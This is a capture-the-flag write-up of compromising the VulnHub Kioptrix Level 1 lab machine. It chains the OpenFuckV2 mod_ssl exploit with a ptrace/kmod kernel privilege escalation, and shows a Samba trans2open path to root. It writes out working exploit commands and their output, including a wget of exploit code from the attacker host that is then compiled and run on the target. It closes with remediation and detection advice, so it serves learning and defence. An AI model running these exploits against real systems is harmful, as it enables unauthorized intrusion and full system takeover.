# Kioptrix Level 1 — Penetration Test & CTF Write-up

**Kill Chain:** `Host Discovery` ➔ `Scanning & Enumeration` ➔ `Initial Foothold` ➔ `Privilege Escalation` ➔ `Root`

**Executive Summary:** Kioptrix Level 1 is a classic, beginner-friendly VulnHub boot-to-root machine designed to teach foundational enumeration, legacy service exploitation, and Linux kernel privilege escalation. By chaining an outdated `mod_ssl` / `OpenSSL` buffer overflow (`OpenFuckV2`) with a local `ptrace/kmod` kernel exploit—and later verifying an instant-root path via Samba `trans2open`—full `root` access was achieved in 2 hours and 20 minutes.

---

## Contents
- [Target Metadata](https://github.com/Shuboy18/CTF/tree/main/vulnhub/kioptrix-level-1#target-metadata)
- [1. Intro and Attack Surface](https://github.com/Shuboy18/CTF/tree/main/vulnhub/kioptrix-level-1#1-intro-and-attack-surface)
- [2. Footprinting and Host Discovery](https://github.com/Shuboy18/CTF/tree/main/vulnhub/kioptrix-level-1#2-footprinting-and-host-discovery)
- [3. Scanning and Enumeration](https://github.com/Shuboy18/CTF/tree/main/vulnhub/kioptrix-level-1#3-scanning-and-enumeration)
- [4. Rabbit Holes and Dead Ends](https://github.com/Shuboy18/CTF/tree/main/vulnhub/kioptrix-level-1#4-rabbit-holes-and-dead-ends)
- [5. Exploitation (Initial Foothold)](https://github.com/Shuboy18/CTF/tree/main/vulnhub/kioptrix-level-1#5-exploitation-initial-foothold)
- [6. Privilege Escalation](https://github.com/Shuboy18/CTF/tree/main/vulnhub/kioptrix-level-1#6-privilege-escalation)
- [7. Alternative Path: Instant Root via Samba (`trans2open`)](https://github.com/Shuboy18/CTF/tree/main/vulnhub/kioptrix-level-1#7-alternative-path-instant-root-via-samba-trans2open)
- [8. Flags and Proof](https://github.com/Shuboy18/CTF/tree/main/vulnhub/kioptrix-level-1#8-flags-and-proof)
- [9. Remediation](https://github.com/Shuboy18/CTF/tree/main/vulnhub/kioptrix-level-1#9-remediation)
- [10. Learnings and Takeaways](https://github.com/Shuboy18/CTF/tree/main/vulnhub/kioptrix-level-1#10-learnings-and-takeaways)

---

## Target Metadata

| Field | Details |
| :--- | :--- |
| **Platform** | VulnHub (Isolated Lab) |
| **Target IP** | `192.168.140.129` |
| **Attacker IP** | `192.168.140.130` |
| **Operating System** | Red Hat Linux 7.2 (Kernel `2.4.7-10` i686) |
| **Difficulty** | Beginner / Intermediate |
| **Time Spent** | `2h 20m` |
| **Key Skills** | `arp-scan`, `nmap`, `gobuster`, `enum4linux`, `searchsploit`, Exploitation, PrivEsc |
| **Status** | **Rooted** (2 Methods) |

---

## 1. Intro and Attack Surface

Hello everyone! I am **Shuboy**, and today we are going to root a very famous machine known as **Kioptrix Level 1**—one of the most iconic VulnHub labs built to mimic a real-world, unpatched legacy Linux server.

Instead of just throwing commands at you like a typical walkthrough, I want to share **how I think** as I move from one clue to the next, including the dead ends, frustrations, and pivots that took me **2 hours and 20 minutes** to conquer this box.

- **Objective:** Gain low-privilege access and escalate to `root` while documenting repeatable reasoning.
- **Initial Hypothesis:** Legacy lab images often expose outdated daemons, weak encryption/authentication, or unpatched local kernel binaries.
- **Scope:** Isolated host-only/NAT lab network only; no external or unauthorized targets.

---

## 2. Footprinting and Host Discovery

First of all, I booted up my Kali Linux and Kioptrix machines. Before doing anything, we need to find our target's IP address. Since we are on the same local network, I ran `arp-scan` as `root` to discover live hosts:

```bash
┌──(root㉿kali)-[/home/hacker]
└─# arp-scan -l
Interface: eth0, type: EN10MB, MAC: 00:0c:29:46:74:3e, IPv4: 192.168.140.130
Starting arp-scan 1.10.0 with 256 hosts (https://github.com/royhills/arp-scan)
192.168.140.1   00:50:56:c0:00:08       (Unknown)
192.168.140.2   00:50:56:ea:bd:f0       (Unknown)
192.168.140.129 00:0c:29:39:fa:2e       (Unknown)
192.168.140.254 00:50:56:e1:e3:71       (Unknown)

Ending arp-scan 1.10.0: 256 hosts scanned in 2.087 seconds. 4 responded
```

### Understanding the Discovered IPs
Notice the `00:50:56` and `00:0c:29` MAC prefixes—both belong to **VMware**:
- **`192.168.140.1`**: Your host machine's virtual network adapter (VMware host interface).
- **`192.168.140.2`**: The virtual default gateway / NAT router.
- **`192.168.140.254`**: The VMware virtual DHCP server.
- **`192.168.140.129`**: **Our target (Kioptrix Level 1)!**

---

## 3. Scanning and Enumeration

### Port and Service Scan (`nmap`)
Now we move to **Scanning & Enumeration**. I used **Network Mapper (`nmap`)** across all 65,535 TCP ports (`-p-`) with aggressive detection (`-A`) and fast timing (`-T4`) to see what services and versions are running.

> **Vulnerable findings are highlighted in red below:**

```diff
┌──(root㉿kali)-[/home/hacker]
└─# nmap -A -T4 -p- 192.168.140.129
Nmap scan report for 192.168.140.129
Host is up (0.00098s latency).
Not shown: 65529 closed tcp ports (reset)
PORT      STATE SERVICE     VERSION
- 22/tcp    open  ssh         OpenSSH 2.9p2 (protocol 1.99)
|_sshv1: Server supports SSHv1
- 80/tcp    open  http        Apache httpd 1.3.20 ((Unix)  (Red-Hat/Linux) mod_ssl/2.8.4 OpenSSL/0.9.6b)
| http-methods:
|_  Potentially risky methods: TRACE
|_http-title: Test Page for the Apache Web Server on Red Hat Linux
111/tcp   open  rpcbind     2 (RPC #100000)
- 139/tcp   open  netbios-ssn Samba smbd (workgroup: MYGROUP)
- 443/tcp   open  ssl/https   Apache/1.3.20 (Unix)  (Red-Hat/Linux) mod_ssl/2.8.4 OpenSSL/0.9.6b
| ssl-cert: Subject: commonName=localhost.localdomain/organizationName=SomeOrganization
| Not valid before: 2009-09-26T09:32:06  Not valid after: 2010-09-26T09:32:06
| sslv2:
- |   SSLv2 supported
|   ciphers:
- |     SSL2_DES_192_EDE3_CBC_WITH_MD5
- |     SSL2_DES_64_CBC_WITH_MD5
- |     SSL2_RC2_128_CBC_WITH_MD5
|     SSL2_RC4_128_WITH_MD5
|     SSL2_RC4_128_EXPORT40_WITH_MD5
|     SSL2_RC4_64_WITH_MD5
- |_    SSL2_RC2_128_CBC_EXPORT40_WITH_MD5
32768/tcp open  status      1 (RPC #100024)
MAC Address: 00:0C:29:39:FA:2E (VMware)

Host script results:
|_nbstat: NetBIOS name: KIOPTRIX, NetBIOS user: <unknown>, NetBIOS MAC: <unknown> (unknown)
|_smb2-time: Protocol negotiation failed (SMB2)
```

### Why These Highlighted Findings Matter
- **Port 22 (`OpenSSH 2.9p2` / Protocol `1.99`):** Protocol `1.99` means the server still supports legacy **SSHv1**, which has known cryptographic and session-hijacking flaws.
- **Port 80 (`Apache 1.3.20` / `mod_ssl 2.8.4` / `OpenSSL 0.9.6b`):** Ancient, end-of-life web stack with public remote code execution vulnerabilities, plus the `TRACE` HTTP method enabled (Cross-Site Tracing risk).
- **Port 139 (`Samba smbd`):** Legacy SMBv1/NetBIOS service—historically a goldmine for unauthenticated remote buffer overflows.
- **Port 443 (`SSLv2` + `CBC` Ciphers):** **SSLv2** is completely broken cryptographically (weak MD5/DES/40-bit export ciphers), and **CBC (Cipher Block Chaining)** mode in older SSL/TLS implementations is vulnerable to padding-oracle and chosen-plaintext attacks that let attackers decrypt traffic block by block.

### Prioritizing the Attack Surface
As a pentester, I sort ports from **most likely to yield a quick win** to least likely:

| Port | Protocol | Service | Version / Banner | Priority | Attacker Reasoning |
| :--- | :--- | :--- | :--- | :--- | :--- |
| **80 / 443** | TCP | `http` / `https` | Apache `1.3.20`, `mod_ssl/2.8.4`, `OpenSSL/0.9.6b` | **High** | Very juicy—check web pages, source code, hidden dirs, and `mod_ssl` CVEs |
| **139** | TCP | `netbios-ssn` | Samba `smbd` (Workgroup: `MYGROUP`) | **High** | Version unknown in Nmap—enumerate with `enum4linux` and check CVEs |
| **22** | TCP | `ssh` | OpenSSH `2.9p2` (SSHv1 supported) | **Low** | Keep in reserve if we find credentials or keys |
| **111 / 32768** | TCP | `rpcbind` / `status` | RPC `#100000` / `#100024` | **Low** | Defer unless web and SMB fail |

---

### Web Enumeration (Ports 80 & 443)
Starting with port 80, browsing to `http://192.168.140.129` shows a default **Red Hat Linux Apache Test Page**.

<img width="1635" height="832" alt="WebPage" src="https://github.com/user-attachments/assets/858f6b54-a020-4a71-b41a-b324ad0ac3d0" />


My very first instinct as a pentester is to **check the page source** for hidden comments or credentials—unfortunately, nothing interesting was there. Next, I wanted to check for `robots.txt` *(a file websites use to tell search engine crawlers which paths not to index—which pentesters love because it often leaks hidden or sensitive directories)* and brute-force directories using `gobuster`:

```bash
┌──(root㉿kali)-[/home/hacker]
└─# gobuster dir -u http://192.168.140.129 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
[+] Url:                     http://192.168.140.129
[+] Status codes:            200,204,301,302,307,401,403
===============================================================
manual               (Status: 301) [Size: 294] [--> http://127.0.0.1/manual/]
usage                (Status: 301) [Size: 293] [--> http://127.0.0.1/usage/]
mrtg                 (Status: 301) [Size: 292] [--> http://127.0.0.1/mrtg/]
test                 (Status: 301) [Size: 290] [--> http://127.0.0.1/test]
Progress: 220558 / 220558 (100.00%)
```

Let's inspect what we found:
1. **`/manual/`**: Discloses `Apache/1.3.20 Server at 127.0.0.1 Port 80`, confirming our Nmap banner.
   <img width="1240" height="350" alt="Apache_manual_directory" src="https://github.com/user-attachments/assets/c976f9d9-a9ff-4f79-81bd-5bb2de601b9a" />
2. **`/usage/`**: Exposes **Webalizer Version 2.01** usage statistics for `kioptrix.level1`—sensitive internal traffic data that should never be public.
   <img width="1602" height="747" alt="Apache_usage" src="https://github.com/user-attachments/assets/706b99d4-3c79-4db3-8d87-1746b7f072fe" />
3. **Wappalyzer Extension**: Confirms the exact stack—`Apache HTTP Server 1.3.20`, `mod_ssl 2.8.4`, `OpenSSL 0.9.6b`, and `UNIX`.
   <img width="492" height="441" alt="Wappalyzer_extension" src="https://github.com/user-attachments/assets/325f1ae5-3a1f-4496-9e32-dc06e1bfa8b4" />
4. **`/test` & `/test.php`**: Seeing `test` pop up in `gobuster` got my hopes up for a second, so I poked around and found `/test.php`—only to see raw `<?php4 print "TEST"; ?>` source code rendered as plain text instead of executing. Just another dead end!
   <img width="1070" height="202" alt="Test php" src="https://github.com/user-attachments/assets/fa890913-7c69-4304-b32b-8ebf85ab3bc9" />

---

### SMB & NetBIOS Enumeration (Port 139)
Since the web directories turned out to be a rabbit hole, I pivoted to **Port 139 (Samba)**. Nmap couldn't grab the exact Samba version, so I fired up `enum4linux -a` hoping it would hand me the version number and maybe an open file share:

```bash
┌──(root㉿kali)-[/home/hacker]
└─# enum4linux -a 192.168.140.129
[+] Got domain/workgroup name: MYGROUP

Looking up status of 192.168.140.129
        KIOPTRIX        <00> -         B <ACTIVE>  Workstation Service
        KIOPTRIX        <20> -         B <ACTIVE>  File Server Service
        MYGROUP         <1d> -         B <ACTIVE>  Master Browser

[+] Server 192.168.140.129 allows sessions using username '', password ''

[+] Got OS info for 192.168.140.129 from srvinfo:
        KIOPTRIX       Wk Sv PrQ Unx NT SNT Samba Server
        platform_id     :       500
        os version      :       4.5
        server type     :       0x9a03

        Sharename       Type      Comment
        ---------       ----      -------
        IPC$            IPC       IPC Service (Samba Server)
        ADMIN$          IPC       IPC Service (Samba Server)
Reconnecting with SMB1 for workgroup listing.

[+] Attempting to map shares on 192.168.140.129
NT_STATUS_NETWORK_ACCESS_DENIED listing \*
//192.168.140.129/IPC$  Mapping: N/A Listing: N/A Writing: N/A

tree connect failed: NT_STATUS_WRONG_PASSWORD
//192.168.140.129/ADMIN$        Mapping: N/A Listing: N/A Writing: N/A

[+] Retieved partial password policy with rpcclient:
Password Complexity: Disabled
Minimum Password Length: 0

[+] Enumerating users using SID S-1-5-21-4157223341-3243572438-1405127623 and logon username '', password ''
S-1-5-21-4157223341-3243572438-1405127623-1000 KIOPTRIX\root (Local User)
S-1-5-21-4157223341-3243572438-1405127623-1002 KIOPTRIX\bin (Local User)
S-1-5-21-4157223341-3243572438-1405127623-1004 KIOPTRIX\daemon (Local User)
...
S-1-5-21-4157223341-3243572438-1405127623-1028 KIOPTRIX\ftp (Local User)
S-1-5-21-4157223341-3243572438-1405127623-1046 KIOPTRIX\squid (Local User)
```

| Category | Discovered Value | Relevance |
| :--- | :--- | :--- |
| **Workgroup / NetBIOS** | `MYGROUP` / `KIOPTRIX` | Confirms target hostname |
| **Null Session** | Allowed (`''` / `''`) | Unauthenticated enumeration possible |
| **OS Info (`srvinfo`)** | `platform_id: 500`, `os version: 4.5`, `server type: 0x9a03` | Legacy **SMBv1** (`Reconnecting with SMB1...`)—maps to **Samba 2.2.1a** |
| **Shares** | `IPC$`, `ADMIN$` | Both locked (`NT_STATUS_NETWORK_ACCESS_DENIED` / `NT_STATUS_WRONG_PASSWORD`) |
| **Password Policy** | Min length `0`, Complexity `Disabled` | Weak policy, though shares are locked |

#### The Frustrating Part: Figuring Out the Exact Samba Version
At first, this honestly annoyed me—`enum4linux` found `IPC$` and `ADMIN$`, **both denied access** (`NT_STATUS_NETWORK_ACCESS_DENIED` and `NT_STATUS_WRONG_PASSWORD`), so there were no readable files or configs to grab. Even worse, it didn't print the actual Samba version! The only real clues it gave me were:
- `Reconnecting with SMB1 for workgroup listing.` (confirming **SMBv1**—and remember Nmap also failed SMB2 negotiation)
- `os version : 4.5` and `server type : 0x9a03`

Thinking Metasploit would easily grab the exact version for me, I tried `auxiliary/scanner/smb/smb_version`—and it *still* came back blank:

```bash
msf > use auxiliary/scanner/smb/smb_version
msf auxiliary(scanner/smb/smb_version) > set RHOSTS 192.168.140.129
msf auxiliary(scanner/smb/smb_version) > set RPORT 139
msf auxiliary(scanner/smb/smb_version) > exploit
[*] 192.168.140.129:139   - SMB Detected (versions: ) (preferred dialect: ) (signatures: optional)
[+] 192.168.140.129:139   -   Host is running Unix
[*] 192.168.140.129:139   -   SMB signing is not required
```

That meant I had to do some manual detective work online. When you search for `Samba` reporting `os version: 4.5` (Windows NT 4.5 emulation) over **SMBv1** (`port 139`) alongside a Red Hat Linux 7.2 / Apache 1.3.20 era system, all signs point straight to **Samba 2.2.1a** (the 2.2.x branch). Checking `searchsploit Samba 2.2` immediately reveals **`trans2open`**, which gives **instant `root`**.

> **My Decision:** Since my goal is to learn and practice **Privilege Escalation** properly, I decided to **hold off** on `trans2open` for now and take the longer, more rewarding route through Apache `mod_ssl` first—then come back to Samba at the end!

---

## 4. Rabbit Holes and Dead Ends

- **Attempt 1 (`/test`, `/test.php`, `/manual`, `/usage`):** I hoped `/test.php` or Webalizer `/usage` might expose an upload form, LFI, or admin panel. Instead, `/test.php` wasn't even executing PHP, and `/usage` only leaked traffic stats—a classic information-disclosure dead end.
- **Attempt 2 (Samba Shares & Metasploit `smb_version`):** `IPC$` and `ADMIN$` were locked behind `NT_STATUS_NETWORK_ACCESS_DENIED` / `NT_STATUS_WRONG_PASSWORD`, and Metasploit returned empty version fields, forcing me to correlate `enum4linux` fingerprints (`SMBv1` + `os version: 4.5` / `0x9a03`) manually.
- **Attempt 3 (Auto-download inside `OpenFuck`):** When `OpenFuck` popped a shell, it automatically tried to `wget` `ptrace-kmod.c` from `pastebin.com` and failed (`Unable to establish SSL connection`) because the lab VM has no internet access—meaning I had to transfer and compile the kernel exploit manually.

---

## 5. Exploitation (Initial Foothold)

Searching Exploit-DB for our Apache `mod_ssl 2.8.4` / `OpenSSL 0.9.6b` banner:

```bash
┌──(hacker㉿kali)-[~]
└─$ searchsploit mod ssl
-----------------------------------------------------------------------------------
 Exploit Title                                                   |  Path
-----------------------------------------------------------------------------------
Apache mod_ssl < 2.8.7 OpenSSL - 'OpenFuckV2.c' Remote Buffer... | unix/remote/764.c
```

### What `OpenFuckV2` Exploits
- **For Non-Technical Readers:** It tricks the web server's encrypted connection handler into overflowing its memory, allowing us to run our own commands on the server.
- **For Technical Readers:** A heap-based buffer overflow in OpenSSL `0.9.6b`'s SSLv2 handshake (`CLIENT-MASTER-KEY` / session ID handling), yielding remote code execution as the `apache` user.

### Execution Steps
1. Clone the updated `OpenFuck` repository and install `libssl-dev` to compile it:
   ```bash
   ┌──(hacker㉿kali)-[~/Desktop]
   └─$ git clone https://github.com/heltonWernik/OpenFuck.git
   ┌──(hacker㉿kali)-[~/Desktop]
   └─$ sudo apt-get install libssl-dev
   ┌──(hacker㉿kali)-[~/Desktop]
   └─$ cd OpenFuck/
   ┌──(hacker㉿kali)-[~/Desktop/OpenFuck]
   └─$ gcc -o OpenFuck OpenFuck.c -lcrypto
   ```
   *(Ignore the compiler warnings—they are just from older C syntax/dependencies.)*

2. Check the target offset list (`./OpenFuck`) for **RedHat Linux 7.2 (`apache-1.3.20-16`)**:
   - `0x6a - RedHat Linux 7.2 (apache-1.3.20-16)1`
   - `0x6b - RedHat Linux 7.2 (apache-1.3.20-16)2`

3. Fire the exploit against port `443` using offset `0x6b`:
   ```bash
   ┌──(hacker㉿kali)-[~/Desktop/OpenFuck]
   └─$ ./OpenFuck 0x6b 192.168.140.129 443 -c 40

   *******************************************************************
   * OpenFuck v3.0.32-root priv8 by SPABAM based on openssl-too-open *
   *******************************************************************
   Connection... 40 of 40
   Establishing SSL connection
   cipher: 0x4043808c   ciphers: 0x80f8050
   Ready to send shellcode
   Spawning shell...
   bash: no job control in this shell
   bash-2.05$
   ```
   *(The exploit's built-in `pastebin.com` fetch fails here since the VM is offline, leaving us cleanly at `bash-2.05$`!)*

---

## 6. Privilege Escalation

### Local Enumeration
First, let's check who we are, what kernel we're running, and what tools are available:

```bash
bash-2.05$ whoami && id
apache
uid=48(apache) gid=48(apache) groups=48(apache)

bash-2.05$ uname -a
Linux kioptrix.level1 2.4.7-10 #1 Thu Sep 6 16:46:36 EDT 2001 i686 unknown
```

Next, I stabilized my environment and checked for SUID binaries and compilers:
- **`echo $PATH` & `export PATH=...`**: Expands our command search path so standard admin binaries (`/sbin`, `/usr/sbin`) work cleanly.
- **`find / -perm -u=s -type f 2>/dev/null`**: Searches the entire filesystem for **SUID binaries** (programs that run with the file owner's—often `root`'s—privileges).
- **`which gcc` & `gcc --version`**: Checks if a C compiler (`gcc 2.96`) is installed on the target so we can compile local exploits directly on Kioptrix.

```bash
bash-2.05$ export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin
bash-2.05$ which gcc && gcc --version
/usr/bin/gcc
2.96
```

Checking `ps aux` and the SUID list didn't show any easy misconfigurations, so I turned to **Kernel Exploits** for `Linux 2.4.7-10` (Red Hat):

```bash
┌──(hacker㉿kali)-[~]
└─$ searchsploit Linux Kernel 2.4 Red hat
-----------------------------------------------------------------------------------
 Exploit Title                                                   |  Path
-----------------------------------------------------------------------------------
Linux Kernel 2.2.x/2.4.x (RedHat) - 'ptrace/kmod' Local Privi... | linux/local/3.c
```

### Escalation Path (`ptrace/kmod` — `3.c`)
1. On Kali, copy `3.c` to Apache's web root and start the web server:
   ```bash
   ┌──(hacker㉿kali)-[~]
   └─$ sudo cp /usr/share/exploitdb/exploits/linux/local/3.c /var/www/html/
   ┌──(hacker㉿kali)-[~]
   └─$ sudo service apache2 start
   ```
2. On Kioptrix (`bash-2.05$`), download, compile, and execute `3.c` in `/tmp`:
   ```bash
   bash-2.05$ cd /tmp
   bash-2.05$ wget http://192.168.140.130/3.c
   bash-2.05$ gcc 3.c -o exp
   bash-2.05$ chmod +x exp
   bash-2.05$ ./exp
   [+] Attached to 2204
   [+] Waiting for signal
   [+] Signal caught
   [+] Shellcode placed at 0x4001189d
   [+] Now wait for suid shell...
   whoami
   root
   ```
   **Bang bang—pwned! We are `root`!**

---

## 7. Alternative Path: Instant Root via Samba (`trans2open`)

Remember that `Samba 2.2.1a` finding we saved for later? Here is how you can get **instant `root`** directly from Port 139 without needing privilege escalation:

1. Download the `trans2open` exploit (`10.c`) from Exploit-DB (`https://www.exploit-db.com/download/10`), rename it, and compile it:
   ```bash
   ┌──(hacker㉿kali)-[~/Downloads]
   └─$ mv 10.c sambal.c
   ┌──(hacker㉿kali)-[~/Downloads]
   └─$ gcc sambal.c -o sambal -lcrypto
   ```
   *(If you hit missing header errors while compiling, install the OpenSSL dev package with `sudo apt-get install libssl-dev`.)*

2. Run the exploit against Kioptrix (`-b 0` for Linux bruteforce mode, `-v` for verbose):
   ```bash
   ┌──(hacker㉿kali)-[~/Downloads]
   └─$ ./sambal -b 0 -v 192.168.140.129
   ```
   It bruteforces the return address and drops you straight into a **`uid=0(root)`** shell!

<img width="1282" height="558" alt="Samba_root" src="https://github.com/user-attachments/assets/34175d10-b0cb-4d45-a725-bddc19f769f5" />

---

## 8. Flags and Proof

| Flag Type | Location / Path | Status |
| :--- | :--- | :--- |
| **User / Foothold** | `apache` (`uid=48`) via `OpenFuckV2` | Verified (`whoami && id`) |
| **Root / System** | `root` (`uid=0`) via `ptrace/kmod` (`3.c`) & Samba `sambal.c` | Verified (`whoami` -> `root`) |

---

## 9. Remediation

- **Patching & Lifecycle:** Migrate off unsupported OS releases (Red Hat Linux 7.2 / Kernel `2.4.7-10`) and upgrade Apache (`1.3.20`), `mod_ssl` (`2.8.4`), OpenSSL (`0.9.6b`), OpenSSH (`2.9p2`), and Samba (`2.2.1a`) to actively maintained versions.
- **Cryptographic Hardening:** Disable `SSLv2`, weak MD5/DES/export ciphers, and vulnerable CBC cipher suites; enforce TLS 1.2+ with AEAD ciphers (e.g., AES-GCM). Disable legacy **SSHv1** (`Protocol 2` only in `sshd_config`).
- **SMB Hardening:** Disable **SMBv1** and NetBIOS over TCP (`139`), require **SMB signing**, and block null sessions so unauthenticated users cannot enumerate local accounts or system metadata.
- **Service & Web Hardening:** Disable unused services (`rpcbind`, unnecessary RPC daemons), disable HTTP `TRACE`, remove default test pages (`/test.php`) and directory listings, and restrict `/manual/` and `/usage/` (Webalizer) to internal admin subnets.
- **Least Privilege & Host Hardening:** Run web services with minimal permissions, restrict access to compilers (`gcc`) in production, and mount `/tmp` with `noexec,nosuid,nodev` to block local exploit compilation and execution.
- **Detection Signal:** Monitor Apache error logs for malformed SSLv2 handshakes / segmentation faults, Samba logs for `trans2open` crash loops, and auditd/EDR alerts for unexpected `gcc` execution in `/tmp` or `ptrace` calls by non-root service accounts (`apache`).

---

## 10. Learnings and Takeaways

- **Mental Trigger:** Whenever I see `os version: 4.5` with `server type: 0x9a03` and `SMBv1` in `enum4linux`, I know it points to **Samba 2.2.x** even if Nmap and Metasploit don't print the version string.
- **Don't Rely on Just One Tool:** When `nmap` and Metasploit `smb_version` failed to give me the exact Samba version, manual correlation and online research saved the day. Tools assist your thinking—they don't replace it.
- **Take the Harder Route to Learn:** Skipping the instant-root Samba exploit at first and going through `OpenFuckV2` ➔ local enumeration ➔ `ptrace/kmod` PrivEsc taught me far more about stabilizing shells, checking `PATH`, and compiling kernel exploits on legacy targets.
- **Command Takeaway:** Exporting a full `PATH` (`export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin`) and checking `which gcc` immediately after getting a restricted service shell saves huge headaches during PrivEsc.
- **Mindset & Persistence:** This box took me **2 hours and 20 minutes**—there were plenty of frustrations, broken exploits, and rabbit holes along the way. **When you hit a wall, take a short break, clear your head, and keep enumerating.** Every failed attempt teaches you what *doesn't* work and pushes you closer to the shell.

**Thank you for reading this! Happy Hacking — Shuboy signing off.**

---
